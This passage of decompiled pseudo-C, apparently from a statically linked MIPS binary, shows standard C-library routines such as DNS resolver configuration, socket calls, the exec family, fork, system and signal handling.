  bool bVar1;
  int __fd;
  int *piVar2;
  int iVar3;
  uint16_t uVar6;
  int iVar4;
  char *pcVar5;
  size_t sVar7;
  int iVar8;
  sockaddr *psVar9;
  char *__src;
  int iVar10;
  undefined *__src_00;
  int iVar11;
  size_t __len;
  uint uVar12;
  undefined4 *puVar13;
  uint uVar14;
  void *__src_01;
  sockaddr local_e8 [5];
  sockaddr local_94;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined1 auStack_78 [12];
  pollfd local_6c;
  size_t local_64;
  int local_60 [2];
  undefined4 *local_58;
  sockaddr *local_54;
  uint local_50;
  uint local_4c;
  undefined1 *local_48;
  code *local_44;
  int local_40;
  pollfd *local_3c;
  size_t *local_38;
  sockaddr *local_34;
  uint local_30;
  size_t local_2c;
  
  local_94.sa_family = 0;
  local_94.sa_data[0] = '\0';
  local_94.sa_data[1] = '\0';
  local_94.sa_data[2] = '\0';
  local_94.sa_data[3] = '\0';
  local_94.sa_data[4] = '\0';
  local_94.sa_data[5] = '\0';
  local_94.sa_data[6] = '\0';
  local_94.sa_data[7] = '\0';
  local_94.sa_data[8] = '\0';
  local_94.sa_data[9] = '\0';
  local_94.sa_data[10] = '\0';
  local_94.sa_data[0xb] = '\0';
  local_94.sa_data[0xc] = '\0';
  local_94.sa_data[0xd] = '\0';
  local_84 = 0;
  local_80 = 0;
  local_7c = 0;
  memset(local_e8,0,0x54);
  pthread_setcancelstate(1,local_60);
  local_4c = *(int *)(param_7 + 0x60) * 1000;
  __src_01 = (void *)(param_7 + 8);
  iVar10 = 2;
  __len = 0x10;
  local_50 = *(int *)(param_7 + 0x58);
  psVar9 = local_e8;
  for (uVar12 = 0; uVar12 < *(uint *)(param_7 + 0x54); uVar12 = uVar12 + 1) {
    if (*(int *)((int)__src_01 + -8) == 2) {
      memcpy(psVar9->sa_data + 2,__src_01,4);
      uVar6 = htons(0x35);
      *(uint16_t *)psVar9->sa_data = uVar6;
      psVar9->sa_family = 2;
    }
    else {
      memcpy(psVar9->sa_data + 6,__src_01,0x10);
      iVar10 = 10;
      uVar6 = htons(0x35);
      *(uint16_t *)psVar9->sa_data = uVar6;
      __len = 0x1c;
      *(undefined4 *)(psVar9[1].sa_data + 6) = *(undefined4 *)((int)__src_01 + -4);
      psVar9->sa_family = 10;
    }
    psVar9 = (sockaddr *)(psVar9[1].sa_data + 10);
    __src_01 = (void *)((int)__src_01 + 0x1c);
  }
  local_94.sa_family = (sa_family_t)iVar10;
  __fd = socket(iVar10,0x80081,0);
  if (__fd < 0) {
    if (((iVar10 != 10) || (piVar2 = __errno_location(), *piVar2 != 0x7c)) ||
       (__fd = socket(2,0x80081,0), __fd < 0)) goto LAB_00047e90;
    iVar10 = 2;
  }
  local_54 = &local_94;
  iVar3 = bind(__fd,local_54,__len);
  local_48 = auStack_78;
  if (-1 < iVar3) {
    _pthread_cleanup_push(local_48,PTR_LAB_00090228 + 0x7ce0,__fd);
    pthread_setcancelstate(local_60[0],(int *)0x0);
    if (iVar10 == 10) {
      local_6c.fd = 0;
      setsockopt(__fd,0x29,0x1a,&local_6c,4);
      __src_00 = PTR_DAT_0008ffd0 + -0x3040;
      psVar9 = local_e8;
      for (uVar14 = 0; uVar12 != uVar14; uVar14 = uVar14 + 1) {
        if (psVar9->sa_family == 2) {
          memcpy(psVar9[1].sa_data + 2,psVar9->sa_data + 2,4);
          memcpy(psVar9->sa_data + 6,__src_00,0xc);
          psVar9->sa_family = 10;
          psVar9->sa_data[2] = '\0';
          psVar9->sa_data[3] = '\0';
          psVar9->sa_data[4] = '\0';
          psVar9->sa_data[5] = '\0';
          psVar9[1].sa_data[6] = '\0';
          psVar9[1].sa_data[7] = '\0';
          psVar9[1].sa_data[8] = '\0';
          psVar9[1].sa_data[9] = '\0';
        }
        psVar9 = (sockaddr *)(psVar9[1].sa_data + 10);
      }
    }
    memset(param_5,0,param_1 << 2);
    local_6c.events = 1;
    bVar1 = local_50 == 0;
    local_50 = (int)local_4c / (int)local_50;
    if (bVar1) {
      trap(0x1c00);
    }
    iVar11 = 0;
    local_44 = (code *)(PTR_LAB_00090228 + 0x7c74);
    local_6c.fd = __fd;
    iVar4 = mtime();
    iVar3 = iVar4 - local_50;
    local_40 = param_1 << 1;
    local_3c = &local_6c;
    local_38 = &local_64;
    iVar10 = iVar4;
    do {
      if (local_4c <= (uint)(iVar10 - iVar4)) {
LAB_000483dc:
        _pthread_cleanup_pop(local_48,1);
        return 0;
      }
      sVar7 = 0;
      if (local_50 <= (uint)(iVar10 - iVar3)) {
        bVar1 = 0 < param_1;
        while (iVar3 = sVar7 * 4, bVar1) {
          if (*(int *)((int)param_5 + iVar3) == 0) {
            local_58 = (undefined4 *)(param_2 + iVar3);
            uVar14 = 0;
            psVar9 = local_e8;
            while (uVar12 != uVar14) {
              local_34 = psVar9;
              local_30 = uVar14;
              local_2c = sVar7;
              sendto(__fd,(void *)*local_58,*(size_t *)(param_3 + iVar3),0x4000,psVar9,__len);
              psVar9 = (sockaddr *)(local_34[1].sa_data + 10);
              sVar7 = local_2c;
              uVar14 = local_30 + 1;
            }
          }
          sVar7 = sVar7 + 1;
          bVar1 = (int)sVar7 < param_1;
        }
        local_58 = (undefined4 *)local_40;
        iVar3 = iVar10;
      }
      iVar10 = poll(local_3c,1,(local_50 - iVar10) + iVar3);
      if (0 < iVar10) {
LAB_00048204:
        do {
          puVar13 = (undefined4 *)(param_4 + iVar11 * 4);
          do {
            local_64 = __len;
            sVar7 = recvfrom(__fd,(void *)*puVar13,param_6,0,local_54,local_38);
            if ((int)sVar7 < 0) goto LAB_00048184;
          } while ((int)sVar7 < 4);
          psVar9 = local_e8;
          local_2c = sVar7;
          for (local_30 = 0; uVar12 != local_30; local_30 = local_30 + 1) {
            local_34 = psVar9;
            iVar10 = memcmp(psVar9,local_54,__len);
            psVar9 = (sockaddr *)(local_34[1].sa_data + 10);
            if (iVar10 == 0) {
              __src = (char *)*puVar13;
              iVar10 = iVar11;
              goto LAB_00048298;
            }
          }
        } while( true );
      }
LAB_00048184:
      iVar10 = (*local_44)();
    } while( true );
  }
  close(__fd);
LAB_00047e90:
  pthread_setcancelstate(local_60[0],(int *)0x0);
  return 0xffffffff;
LAB_00048298:
  if (param_1 <= iVar10) goto LAB_000481fc;
  pcVar5 = *(char **)(param_2 + iVar10 * 4);
  if ((*__src == *pcVar5) && (__src[1] == pcVar5[1])) goto LAB_000482dc;
  iVar10 = iVar10 + 1;
  goto LAB_00048298;
LAB_000481fc:
  if (iVar10 != param_1) {
LAB_000482dc:
    iVar8 = iVar10 * 4;
    if (*(size_t *)((int)param_5 + iVar8) == 0) {
      if (((byte)__src[3] & 0xf) == 2) {
        if (local_58 != (undefined4 *)0x0) {
          local_58 = (undefined4 *)((int)local_58 + -1);
          sendto(__fd,*(void **)(param_2 + iVar8),*(size_t *)(param_3 + iVar8),0x4000,
                 (sockaddr *)((int)local_e8 + local_30 * 0x1c),__len);
        }
      }
      else if ((-10 >> ((byte)__src[3] & 0xf) & 1U) == 0) {
        *(size_t *)((int)param_5 + iVar8) = local_2c;
        if (iVar11 == iVar10) {
          for (; iVar11 < param_1; iVar11 = iVar11 + 1) {
            if (*(int *)((int)param_5 + iVar11 * 4) == 0) goto LAB_00048204;
          }
        }
        else {
          memcpy(*(void **)(param_4 + iVar8),__src,local_2c);
        }
        if (iVar11 == param_1) goto LAB_000483dc;
      }
    }
  }
  goto LAB_00048204;
}

// ---- __isspace @ 000483f4 ----

bool __isspace(int param_1)

{
  return param_1 == 0x20 || param_1 - 9U < 5;
}

// ---- __get_resolv_conf @ 00048410 ----

undefined4 __get_resolv_conf(int param_1,undefined1 *param_2,uint param_3)

{
  undefined *puVar1;
  _IO_FILE *__stream;
  char *pcVar2;
  uint *puVar3;
  int iVar4;
  ulong uVar5;
  size_t sVar6;
  int iVar7;
  char *__s2;
  undefined1 auStack_2c8 [256];
  char acStack_1c8 [6];
  char local_1c2;
  char local_1c1 [4];
  char local_1bd [245];
  undefined1 auStack_c8 [144];
  char *local_38 [2];
  char *local_30;
  
  *(undefined4 *)(param_1 + 0x5c) = 1;
  *(undefined4 *)(param_1 + 0x60) = 5;
  *(undefined4 *)(param_1 + 0x58) = 2;
  if (param_2 != (undefined1 *)0x0) {
    *param_2 = 0;
  }
  __stream = (_IO_FILE *)__fopen_rb_ca(PTR_DAT_0008ffd0 + -0x3030,auStack_c8,auStack_2c8,0x100);
  puVar1 = PTR_DAT_0008ffd0;
  iVar7 = 0;
  if (__stream == (_IO_FILE *)0x0) {
    puVar3 = (uint *)__errno_location();
    if (0x14 < *puVar3) {
      return 0xffffffff;
    }
    if ((0x102004U >> (*puVar3 & 0x1f) & 1) == 0) {
      return 0xffffffff;
    }
  }
  else {
    __s2 = PTR_DAT_0008ffd0 + -0x301c;
LAB_000484b8:
    pcVar2 = fgets_unlocked(acStack_1c8,0x100,__stream);
    if (pcVar2 != (char *)0x0) {
      pcVar2 = strchr(acStack_1c8,10);
      if ((pcVar2 == (char *)0x0) && ((__stream->_flags & 0x10U) == 0)) {
        do {
          iVar4 = getc(__stream);
          if (iVar4 == 10) break;
        } while (iVar4 != -1);
      }
      else {
        iVar4 = strncmp(acStack_1c8,__s2,7);
        if ((iVar4 == 0) && (iVar4 = __isspace((int)local_1c1[0]), iVar4 != 0)) {
          pcVar2 = strstr(acStack_1c8,PTR_DAT_0008ffd0 + -0x3014);
          if ((pcVar2 != (char *)0x0) && ((int)pcVar2[6] - 0x30U < 10)) {
            local_30 = pcVar2 + 6;
            uVar5 = strtoul(pcVar2 + 6,local_38,10);
            if (local_38[0] != local_30) {
              if (0xf < uVar5) {
                uVar5 = 0xf;
              }
              *(ulong *)(param_1 + 0x5c) = uVar5;
            }
          }
          pcVar2 = strstr(acStack_1c8,PTR_DAT_0008ffd0 + -0x300c);
          if ((pcVar2 != (char *)0x0) && ((int)pcVar2[9] - 0x30U < 10)) {
            local_30 = pcVar2 + 9;
            uVar5 = strtoul(pcVar2 + 9,local_38,10);
            if (local_38[0] != local_30) {
              if (10 < uVar5) {
                uVar5 = 10;
              }
              *(ulong *)(param_1 + 0x58) = uVar5;
            }
          }
          pcVar2 = strstr(acStack_1c8,PTR_DAT_0008ffd0 + -0x3000);
          if ((pcVar2 != (char *)0x0) && (((int)pcVar2[8] - 0x30U < 10 || (pcVar2[8] == 0x2e)))) {
            uVar5 = strtoul(pcVar2 + 8,local_38,10);
            if (local_38[0] != pcVar2 + 8) {
              if (0x3c < uVar5) {
                uVar5 = 0x3c;
              }
              *(ulong *)(param_1 + 0x60) = uVar5;
            }
          }
        }
        else {
          iVar4 = strncmp(acStack_1c8,puVar1 + -0x2ff4,10);
          if (iVar4 == 0) {
            iVar4 = __isspace((int)local_1c1[3]);
            if (iVar4 == 0) goto LAB_00048850;
            pcVar2 = local_1bd;
            if (iVar7 < 3) {
              while (iVar4 = __isspace((int)*pcVar2), iVar4 != 0) {
                pcVar2 = pcVar2 + 1;
              }
              while ((local_38[0] = pcVar2, *pcVar2 != '\0' && (iVar4 = __isspace(), iVar4 == 0))) {
                pcVar2 = pcVar2 + 1;
              }
              *pcVar2 = '\0';
              iVar4 = __lookup_ipliteral(param_1 + iVar7 * 0x1c);
              if (0 < iVar4) {
                iVar7 = iVar7 + 1;
              }
            }
          }
          else {
LAB_00048850:
            if ((param_2 != (undefined1 *)0x0) &&
               ((iVar4 = strncmp(acStack_1c8,PTR_DAT_0008ffd0 + -0x2fe8,6), iVar4 == 0 ||
                (iVar4 = strncmp(acStack_1c8,PTR_DAT_0008ffd0 + -0x2fe0,6), iVar4 == 0)))) {
              pcVar2 = local_1c1;
              iVar4 = __isspace((int)local_1c2);
              if (iVar4 != 0) {
                while (iVar4 = __isspace((int)*pcVar2), iVar4 != 0) {
                  pcVar2 = pcVar2 + 1;
                }
                sVar6 = strlen(pcVar2);
                if (sVar6 < param_3) {
                  memcpy(param_2,pcVar2,sVar6 + 1);
                }
              }
            }
          }
        }
      }
      goto LAB_000484b8;
    }
    __fclose_ca(__stream);
    if (iVar7 != 0) goto LAB_00048514;
  }
  iVar7 = 1;
  __lookup_ipliteral(param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26b8,0);
LAB_00048514:
  *(int *)(param_1 + 0x54) = iVar7;
  return 0;
}

// ---- send @ 0004891c ----

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = sendto(__fd,__buf,__n,__flags,(sockaddr *)0x0,0);
  return sVar1;
}

// ---- sendto @ 00048958 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x1054,__fd,__buf,__n,__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- __syscall6.constprop.0 @ 000489b4 ----

undefined4 __syscall6_constprop_0(void)

{
  undefined4 uVar1;
  int in_a3;
  
  uVar1 = 0x1055;
  syscall(0);
  if (in_a3 != 0) {
    uVar1 = 0xffffefab;
  }
  return uVar1;
}

// ---- setsockopt @ 000489ec ----

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  undefined4 uVar4;
  uint local_28;
  uint local_24;
  
  iVar1 = __syscall6_constprop_0();
  if ((iVar1 != -99) || (__level != 0xffff)) goto LAB_00048ad0;
  if (__optname < 0x41) {
    if (__optname < 0x3f) goto LAB_00048ad0;
    uVar4 = 0x1d;
    if (__optname != 0x3f) {
      uVar4 = 0x23;
    }
  }
  else {
    if ((1 < __optname - 0x42U) || (iVar1 = -0x16, __optlen < 0x10)) goto LAB_00048ad0;
    uVar3 = *(uint *)((int)__optval + 4);
    uVar2 = *(uint *)((int)__optval + 0xc);
    if ((uint)(uVar3 + 0x80000000 < uVar3) + *__optval != 0) {
      iVar1 = -0x7a;
      goto LAB_00048ad0;
    }
    uVar4 = 0x1006;
    if (__optname != 0x42) {
      uVar4 = 0x1005;
    }
    if ((uint)(uVar2 + 0x80000000 < uVar2) + *(int *)((int)__optval + 8) != 0) {
      uVar2 = 0x7fffffff - (*(int *)((int)__optval + 8) >> 0x1f);
    }
    __optlen = 8;
    __optval = &local_28;
    local_28 = uVar3;
    local_24 = uVar2;
  }
  iVar1 = __syscall6_constprop_0(__fd,0xffff,uVar4,__optval,__optlen);
LAB_00048ad0:
  iVar1 = __syscall_ret(iVar1);
  return iVar1;
}

// ---- socket @ 00048b5c ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  syscall(0);
  iVar1 = __syscall_ret(0x1057,__type,__protocol);
  return iVar1;
}

// ---- rand_r @ 00048c90 ----

int rand_r(uint *__seed)

{
  uint uVar1;
  
  uVar1 = *__seed * 0x41c64e6d + 0x3039;
  *__seed = uVar1;
  uVar1 = uVar1 >> 0xb ^ uVar1;
  uVar1 = uVar1 ^ (uVar1 & 0x13a58ad) << 7;
  uVar1 = uVar1 ^ (uVar1 & 0x1df8c) << 0xf;
  return (uVar1 ^ uVar1 >> 0x12) >> 1;
}

// ---- execl @ 00048ce8 ----

int execl(char *__path,char *__arg,...)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  char **__argv;
  int in_a2;
  int iVar4;
  undefined4 in_a3;
  int iVar5;
  int local_res8 [2];
  
  local_res8[0] = in_a2;
  piVar2 = local_res8;
  local_res8[1] = in_a3;
  iVar4 = 1;
  piVar3 = piVar2;
  do {
    iVar1 = iVar4;
    iVar5 = *piVar3;
    piVar3 = piVar3 + 1;
    iVar4 = iVar1 + 1;
  } while (iVar5 != 0);
  __argv = (char **)(&stack0xffffffe8 + -((iVar1 + 1) * 4 + 7U & 0xfffffff8));
  *__argv = __arg;
  for (iVar4 = 1; iVar1 != iVar4; iVar4 = iVar4 + 1) {
    __argv[iVar4] = (char *)*piVar2;
    piVar2 = piVar2 + 1;
  }
  __argv[iVar1] = (char *)0x0;
  iVar4 = execv(__path,__argv);
  return iVar4;
}

// ---- execlp @ 00048da4 ----

int execlp(char *__file,char *__arg,...)

{
  int iVar1;
  int *piVar2;
  int *piVar3;
  char **__argv;
  int in_a2;
  int iVar4;
  undefined4 in_a3;
  int iVar5;
  int local_res8 [2];
  
  local_res8[0] = in_a2;
  piVar2 = local_res8;
  local_res8[1] = in_a3;
  iVar4 = 1;
  piVar3 = piVar2;
  do {
    iVar1 = iVar4;
    iVar5 = *piVar3;
    piVar3 = piVar3 + 1;
    iVar4 = iVar1 + 1;
  } while (iVar5 != 0);
  __argv = (char **)(&stack0xffffffe8 + -((iVar1 + 1) * 4 + 7U & 0xfffffff8));
  *__argv = __arg;
  for (iVar4 = 1; iVar1 != iVar4; iVar4 = iVar4 + 1) {
    __argv[iVar4] = (char *)*piVar2;
    piVar2 = piVar2 + 1;
  }
  __argv[iVar1] = (char *)0x0;
  iVar4 = execvp(__file,__argv);
  return iVar4;
}

// ---- execv @ 00048e60 ----

int execv(char *__path,char **__argv)

{
  int iVar1;
  
  iVar1 = execve(__path,__argv,*(char ***)PTR_environ_000906a8);
  return iVar1;
}

// ---- execve @ 00048e80 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfab;
  }
  else {
    uVar2 = 0xfffff055;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- execvpe @ 00048ec0 ----

int execvpe(char *__file,char **__argv,char **__envp)

{
  char cVar1;
  bool bVar2;
  undefined *puVar3;
  char *__string;
  int *piVar4;
  char *pcVar5;
  int iVar6;
  size_t sVar7;
  size_t sVar8;
  uint __n;
  char *__path;
  
  __string = getenv(PTR_DAT_0008ffd0 + -0x7714);
  piVar4 = __errno_location();
  *piVar4 = 2;
  if (*__file != '\0') {
    pcVar5 = strchr(__file,0x2f);
    if (pcVar5 != (char *)0x0) {
      iVar6 = execve(__file,__argv,__envp);
      return iVar6;
    }
    if (__string == (char *)0x0) {
      __string = PTR_DAT_0008ffd0 + -0x2fd8;
    }
    sVar7 = strnlen(__file,0x100);
    if (sVar7 < 0x100) {
      sVar8 = strnlen(__string,0xfff);
      puVar3 = PTR_strchrnul_000906d4;
      bVar2 = false;
      while( true ) {
        pcVar5 = (char *)(*(code *)puVar3)(__string,0x3a);
        __n = (int)pcVar5 - (int)__string;
        __path = &stack0xffffffb8 + -(sVar7 + 1 + sVar8 + 1 + 7 & 0xfffffff8);
        if (__n < sVar8 + 1) {
          memcpy(__path,__string,__n);
          __path[__n] = '/';
          memcpy(__path + (__string < pcVar5) + __n,__file,sVar7 + 1);
          execve(__path,__argv,__envp);
          iVar6 = *piVar4;
          if (iVar6 == 0xd) {
            bVar2 = true;
          }
          else if ((iVar6 != 0x14) && (iVar6 != 2)) {
            return -1;
          }
          cVar1 = *pcVar5;
        }
        else {
          cVar1 = *pcVar5;
        }
        if (cVar1 == '\0') break;
        __string = pcVar5 + 1;
      }
      if (!bVar2) {
        return -1;
      }
      iVar6 = 0xd;
    }
    else {
      iVar6 = 0x4e;
    }
    *piVar4 = iVar6;
  }
  return -1;
}

// ---- execvp @ 0004914c ----

int execvp(char *__file,char **__argv)

{
  int iVar1;
  
  iVar1 = execvpe(__file,__argv,*(char ***)PTR_environ_000906a8);
  return iVar1;
}

// ---- dummy @ 0004916c ----

void dummy(void)

{
  return;
}

// ---- fork @ 00049174 ----
__pid_t fork(void)

{
  char cVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  int iVar7;
  int iVar8;
  undefined4 in_HW_ULR;
  undefined1 auStack_a8 [128];
  
  dummy(0xffffffff);
  __block_app_sigs(auStack_a8);
  cVar1 = PTR___libc_00090698[3];
  if ('\0' < cVar1) {
    dummy(0xffffffff);
    __inhibit_ptc();
    puVar5 = (undefined4 *)(PTR_PTR_0008ff24 + -0x464);
    puVar6 = (undefined4 *)(PTR_PTR_0008ff24 + -0x438);
    do {
      if (*(int *)*puVar5 != 0) {
        __lock();
      }
      puVar5 = puVar5 + 1;
    } while (puVar6 != puVar5);
    __malloc_atfork(0xffffffff);
    __tl_lock();
  }
  iVar4 = getHWRegister(in_HW_ULR);
  iVar8 = *(int *)(iVar4 + -0x7068);
  iVar2 = _Fork();
  piVar3 = __errno_location();
  iVar7 = *piVar3;
  if ('\0' < cVar1) {
    if (iVar2 == 0) {
      for (; iVar8 != iVar4 + -0x7070; iVar8 = *(int *)(iVar8 + 8)) {
        *(undefined4 *)(iVar8 + 0x10) = 0xffffffff;
      }
      puVar5 = *(undefined4 **)PTR___vmlock_lockptr_000907a4;
      if (puVar5 != (undefined4 *)0x0) {
        *puVar5 = 0;
        puVar5[1] = 0;
      }
    }
    __tl_unlock();
    __malloc_atfork(iVar2 == 0);
    puVar5 = (undefined4 *)(PTR_PTR_0008ff24 + -0x464);
    puVar6 = (undefined4 *)(PTR_PTR_0008ff24 + -0x438);
    do {
      if (*(undefined4 **)*puVar5 != (undefined4 *)0x0) {
        if (iVar2 == 0) {
          **(undefined4 **)*puVar5 = 0;
        }
        else {
          __unlock();
        }
      }
      puVar5 = puVar5 + 1;
    } while (puVar6 != puVar5);
    __release_ptc();
    dummy(iVar2 == 0);
  }
  __restore_sigs(auStack_a8);
  dummy(iVar2 == 0);
  if (iVar2 < 0) {
    *piVar3 = iVar7;
  }
  return iVar2;
}

// ---- system @ 00049434 ----

int system(char *__command)

{
  int iVar1;
  __pid_t _Var2;
  int *piVar3;
  int iVar4;
  posix_spawnattr_t pStack_438;
  _union_1051 local_2e8 [35];
  _union_1051 local_25c [35];
  _union_1051 local_1d0;
  sigset_t sStack_1cc;
  sigset_t sStack_144;
  sigset_t sStack_c4;
  char *local_44;
  undefined *local_40;
  char *local_3c;
  undefined4 local_38;
  int local_34;
  __pid_t local_30 [2];
  _union_1051 *local_28;
  
  memset(&sStack_1cc,0,0x88);
  local_34 = -1;
  local_1d0 = (_union_1051)0x1;
  pthread_testcancel();
  iVar4 = 1;
  if (__command != (char *)0x0) {
    local_28 = &local_1d0;
    sigaction(2,(sigaction *)local_28,(sigaction *)local_25c);
    sigaction(3,(sigaction *)local_28,(sigaction *)local_2e8);
    sigaddset(&sStack_1cc,0x12);
    sigprocmask(1,&sStack_1cc,&sStack_c4);
    sigemptyset(&sStack_144);
    if (local_25c[0].sa_handler != (__sighandler_t)0x1) {
      sigaddset(&sStack_144,2);
    }
    if (local_2e8[0].sa_handler != (__sighandler_t)0x1) {
      sigaddset(&sStack_144,3);
    }
    posix_spawnattr_init(&pStack_438);
    posix_spawnattr_setsigmask(&pStack_438,&sStack_c4);
    posix_spawnattr_setsigdefault(&pStack_438,&sStack_144);
    posix_spawnattr_setflags(&pStack_438,0xc);
    local_44 = PTR_DAT_0008ffd0 + -0x4dc0;
    local_40 = PTR_DAT_0008ffd0 + -0x2fb4;
    local_38 = 0;
    local_3c = __command;
    iVar1 = posix_spawn(local_30,PTR_DAT_0008ffd0 + -0x6fd8,(posix_spawn_file_actions_t *)0x0,
                        &pStack_438,&local_44,*(char ***)PTR_environ_000906a8);
    posix_spawnattr_destroy(&pStack_438);
    if (iVar1 == 0) {
      do {
        _Var2 = waitpid(local_30[0],&local_34,0);
        if (-1 < _Var2) break;
        piVar3 = __errno_location();
      } while (*piVar3 == 4);
    }
    sigaction(2,(sigaction *)local_25c,(sigaction *)0x0);
    sigaction(3,(sigaction *)local_2e8,(sigaction *)0x0);
    sigprocmask(3,&sStack_c4,(sigset_t *)0x0);
    iVar4 = local_34;
    if (iVar1 != 0) {
      piVar3 = __errno_location();
      *piVar3 = iVar1;
      iVar4 = local_34;
    }
  }
  return iVar4;
}

// ---- waitpid @ 0004971c ----

__pid_t waitpid(__pid_t __pid,int *__stat_loc,int __options)

{
  undefined4 uVar1;
  __pid_t _Var2;
  
  uVar1 = __syscall_cp(0x1012,__pid,__stat_loc,__options,0,0,0);
  _Var2 = __syscall_ret(uVar1);
  return _Var2;
}

// ---- poll @ 00049770 ----

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x105c,__fds,__nfds,__timeout,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}

// ---- __select_time64 @ 000497c4 ----

void __select_time64(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                    uint *param_5)

{
  longlong lVar1;
  uint uVar2;
  int iVar3;
  undefined8 *puVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  DItype DVar9;
  undefined4 in_stack_ffffff98;
  undefined4 in_stack_ffffff9c;
  undefined4 in_stack_ffffffa0;
  undefined4 in_stack_ffffffa4;
  undefined8 local_50;
  int local_48;
  int local_44;
  undefined4 local_40;
  undefined4 local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  
  if (param_5 == (uint *)0x0) {
    uVar2 = 0;
    uVar5 = 0;
    uVar6 = 0;
    uVar7 = 0;
  }
  else {
    uVar6 = *param_5;
    uVar2 = param_5[2];
    uVar7 = param_5[1];
    uVar5 = param_5[3];
    if ((int)(uVar6 | uVar2) < 0) {
      iVar3 = -0x16;
      goto LAB_0004983c;
    }
  }
  local_38 = uVar5;
  local_34 = uVar2;
  local_30 = uVar6;
  DVar9 = __divdi3(CONCAT44(in_stack_ffffff98,in_stack_ffffff9c),
                   CONCAT44(in_stack_ffffffa0,in_stack_ffffffa4));
  iVar3 = (int)((ulonglong)DVar9 >> 0x20);
  if (((int)(0x7fffffff - local_30) < iVar3) ||
     ((iVar3 == 0x7fffffff - local_30 && (~uVar7 < (uint)DVar9)))) {
    iVar3 = 999999999;
    uVar2 = 999999;
    lVar1 = 0x7fffffffffffffff;
  }
  else {
    lVar1 = DVar9 + CONCAT44(local_30,uVar7);
    uVar8 = (undefined4)lVar1;
    DVar9 = __moddi3(CONCAT44(in_stack_ffffff98,in_stack_ffffff9c),
                     CONCAT44(in_stack_ffffffa0,in_stack_ffffffa4));
    uVar2 = (uint)DVar9;
    if ((int)((ulonglong)(lVar1 + 0x80000000) >> 0x20) == 0) goto LAB_0004999c;
    iVar3 = uVar2 * 1000;
  }
  uVar8 = (undefined4)lVar1;
  puVar4 = (undefined8 *)0x0;
  if (param_5 != (uint *)0x0) {
    local_48 = iVar3 >> 0x1f;
    puVar4 = &local_50;
    local_50 = lVar1;
    local_44 = iVar3;
  }
  local_3c = 0x10;
  local_40 = 0;
  local_38 = uVar2;
  iVar3 = __syscall_cp(0x113d,param_1,param_2,param_3,param_4,puVar4,&local_40);
  uVar2 = local_38;
  if (iVar3 != -0x59) {
LAB_0004983c:
    __syscall_ret(iVar3);
    return;
  }
LAB_0004999c:
  puVar4 = (undefined8 *)0x0;
  if (param_5 != (uint *)0x0) {
    local_50 = CONCAT44(uVar8,uVar2);
    puVar4 = &local_50;
  }
  uVar8 = __syscall_cp(0x102e,param_1,param_2,param_3,param_4,puVar4,0);
  __syscall_ret(uVar8);
  return;
}

// ---- __syscall4.constprop.0.isra.0 @ 00049a30 ----

undefined4 __syscall4_constprop_0_isra_0(void)

{
  syscall(0);
  return 0x1063;
}

// ---- __block_all_sigs @ 00049a44 ----

void __block_all_sigs(undefined4 param_1)

{
  __syscall4_constprop_0_isra_0(1,PTR_DAT_0008ffd0 + -0x2fa0,param_1);
  return;
}

// ---- __block_app_sigs @ 00049a6c ----

void __block_app_sigs(undefined4 param_1)

{
  __syscall4_constprop_0_isra_0(1,PTR_DAT_0008ffd0 + -0x2fb0,param_1);
  return;
}

// ---- __restore_sigs @ 00049a94 ----

void __restore_sigs(undefined4 param_1)

{
  __syscall4_constprop_0_isra_0(3,param_1,0);
  return;
}

// ---- kill @ 00049ab8 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfc5;
  }
  else {
    uVar2 = 0xfffff03b;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- raise @ 00049af8 ----

int raise(int __sig)

{
  undefined4 uVar1;
  int in_a3;
  undefined4 in_HW_ULR;
  undefined1 auStack_90 [128];
  int local_10;
  
  __block_app_sigs(auStack_90);
  getHWRegister(in_HW_ULR);
  syscall(0);
  if (in_a3 == 0) {
    uVar1 = 0x108c;
  }
  else {
    uVar1 = 0xffffef74;
  }
  local_10 = __syscall_ret(uVar1,__sig);
  __restore_sigs(auStack_90);
  return local_10;
}

// ---- __get_handler_set @ 00049b98 ----

void __get_handler_set(void *param_1)

{
  memcpy(param_1,PTR_DAT_00090148 + -0x2f74,0x10);
  return;
}

// ---- __libc_sigaction @ 00049bb8 ----
void __libc_sigaction(int param_1,uint *param_2)

{
  undefined1 auStack_24 [16];
  undefined *local_14;
  
  if (param_2 != (uint *)0x0) {
    if (1 < *param_2) {
      SYNC(0);
      *(uint *)(PTR_DAT_00090148 + (param_1 - 1U >> 5) * 4 + -0x2f74) =
           1 << (param_1 - 1U & 0x1f) |
           *(uint *)(PTR_DAT_00090148 + (param_1 - 1U >> 5) * 4 + -0x2f74);
      SYNC(0);
      if ((PTR___libc_00090698[1] == '\0') && (*(int *)(PTR_DAT_00090148 + -0x2f64) == 0)) {
        syscall(0);
        *(undefined4 *)(PTR_DAT_00090148 + -0x2f64) = 1;
      }
      if ((param_2[0x21] & 0x10000000) == 0) {
        SYNC(0);
        *(undefined4 *)PTR___eintr_valid_flag_000907d4 = 1;
        SYNC(0);
      }
    }
